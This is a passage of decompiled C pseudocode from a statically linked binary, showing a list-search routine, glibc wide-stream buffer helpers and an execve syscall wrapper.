    piVar6 = piVar8 + 1;
    iVar7 = 0;
    iVar10 = 0;
    do {
      if (*piVar6 != 0) {
        do {
          piVar1 = piVar2 + 2;
          iVar4 = *piVar6;
          piVar12 = piVar6;
          do {
            piVar3 = piVar1;
            iVar11 = *piVar3;
            uVar5 = iVar11 - iVar4;
            if (uVar5 != 0) {
              uVar5 = 1;
            }
            if (iVar11 == 0) {
              uVar5 = uVar5 | 1;
            }
            if (uVar5 != 0) goto joined_r0x00059ed0;
            piVar12 = piVar12 + 1;
            iVar4 = *piVar12;
            piVar1 = piVar3 + 1;
          } while (iVar4 != 0);
          iVar11 = piVar3[1];
joined_r0x00059ed0:
          if (iVar11 == 0) goto LAB_00059ed4;
          piVar2 = (int *)*piVar2;
          if (piVar2 == (int *)0x0) goto joined_r0x00059efc;
        } while( true );
      }
      while (piVar12 = piVar6, piVar2[2] != 0) {
        piVar2 = (int *)*piVar2;
        if (piVar2 == (int *)0x0) goto joined_r0x00059efc;
      }
LAB_00059ed4:
      iVar4 = (int)piVar12 - (int)piVar8 >> 2;
      if (iVar7 < iVar4) {
        iVar10 = piVar2[1];
      }
      piVar2 = (int *)*piVar2;
      if (iVar7 < iVar4) {
        iVar7 = iVar4;
        piVar9 = piVar12;
      }
    } while (piVar2 != (int *)0x0);
joined_r0x00059efc:
    if (iVar10 != 0) {
      *(ushort *)(param_2 + 0xe) = *(ushort *)(param_2 + 0xe) | (ushort)iVar10;
      *param_1 = piVar9;
      return 0;
    }
  }
  return 1;
}

// ---- _IO_switch_to_main_wget_area @ 0005ae44 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  undefined4 uVar4;
  
  puVar3 = (undefined4 *)param_1[0x17];
  uVar1 = puVar3[8];
  uVar4 = puVar3[1];
  *param_1 = *param_1 & 0xfffffeff;
  uVar2 = puVar3[2];
  *puVar3 = uVar1;
  puVar3[1] = puVar3[10];
  puVar3[10] = uVar4;
  puVar3[2] = uVar1;
  puVar3[8] = uVar2;
  return;
}

// ---- _IO_switch_to_wget_mode @ 0005b430 ----

undefined4 _IO_switch_to_wget_mode(uint *param_1)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  uint *puVar4;
  
  puVar4 = (uint *)param_1[0x17];
  uVar3 = puVar4[4];
  if (puVar4[3] < uVar3) {
    iVar1 = (**(code **)(puVar4[0x22] + 0xc))(param_1,0xffffffff);
    if (iVar1 == -1) {
      return 0xffffffff;
    }
    puVar4 = (uint *)param_1[0x17];
    uVar3 = puVar4[4];
  }
  uVar2 = *param_1;
  if ((uVar2 & 0x100) == 0) {
    puVar4[2] = puVar4[6];
    if (puVar4[1] < uVar3) {
      puVar4[1] = uVar3;
    }
  }
  else {
    puVar4[2] = puVar4[9];
  }
  *puVar4 = uVar3;
  puVar4[5] = uVar3;
  puVar4[3] = uVar3;
  *param_1 = uVar2 & 0xfffff7ff;
  return 0;
}

// ---- execve @ 0005e5e0 ----

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  
  software_interrupt(0);
  if (__path < (char *)0xfffff000) {
    return (int)__path;
  }
  iVar1 = __syscall_error();
  return iVar1;
}
